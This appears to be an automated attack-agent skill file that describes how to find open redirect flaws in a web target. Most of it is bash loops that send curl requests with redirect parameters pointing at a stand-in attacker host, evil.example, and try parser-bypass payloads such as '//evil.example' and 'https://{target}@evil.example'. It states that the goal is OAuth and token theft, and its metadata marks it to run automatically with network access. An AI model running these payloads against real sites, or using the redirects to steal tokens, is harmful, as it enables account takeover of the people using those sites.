---
id: gap-web-open-redirect
name: Open redirect
description: Test redirect parameters for external destinations and bypass filters.
category: web
triggers: [open redirect, redirect, location, next]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-login-bypass-37376e]
references: [skill:web-category-overview, skill:challenge-login-bypass-37376e]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Open redirect

## Steps

### 1. Try common parameters

```bash
for p in "next" "url" "redirect" "return" "continue" "dest"; do
  echo "== $p"
  curl -sS -D - --max-time 10 -G --data-urlencode "$p=https://evil.example" \
    "{target}" -o /dev/null 2>/dev/null | grep -aiE '^location:'
done
```

### 2. Try parser bypasses

```bash
for v in "https://evil.example" "//evil.example" "/\\evil.example" "https://{target}@evil.example"; do
  curl -sS -D - --max-time 10 -G --data-urlencode "next=$v" "{target}" -o /dev/null 2>/dev/null \
    | grep -aiE '^location:.*evil'
done
```

## Expected

A redirect to an attacker-controlled host, useful for OAuth/token theft.
